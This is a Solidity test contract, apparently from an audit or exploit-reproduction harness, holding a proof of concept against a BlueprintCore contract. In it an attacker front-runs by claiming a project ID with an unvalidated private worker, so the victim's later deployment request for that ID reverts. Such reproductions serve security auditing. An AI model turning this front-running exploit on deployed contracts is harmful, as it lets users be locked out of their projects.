// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_447_L03_r3 is ExhibitHarness {
    address internal attacker = address(0xA77AC);
    address internal victim = address(0xB0B);
    address internal maliciousWorker = address(0xBAD);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(attacker);
        _victim(victim);

        // Probe before: victim legitimately creates a deployment request for projectA
        bytes32 pidA = keccak256("projectA");
        vm.prank(victim);
        bool okBefore = _probe(
            "deployRequest",
            address(blueprint),
            abi.encodeCall(
                BlueprintCore.createProjectIDAndDeploymentRequest,
                (pidA, "proposal", "url")
            )
        );
        assertTrue(okBefore, "before probe failed");

        // Attack: attacker front-runs by creating projectB with an unvalidated private worker
        bytes32 pidB = keccak256("projectB");
        vm.prank(attacker);
        blueprint.createProjectIDAndPrivateDeploymentRequest(pidB, "proposal", maliciousWorker, "url");

        // Probe after: victim's fresh deployment request for projectB now reverts (projectId locked)
        vm.prank(victim);
        bool okAfter = _probe(
            "deployRequest",
            address(blueprint),
            abi.encodeCall(
                BlueprintCore.createProjectIDAndDeploymentRequest,
                (pidB, "proposal", "url")
            )
        );
        assertFalse(okAfter, "after probe should fail");
    }
}
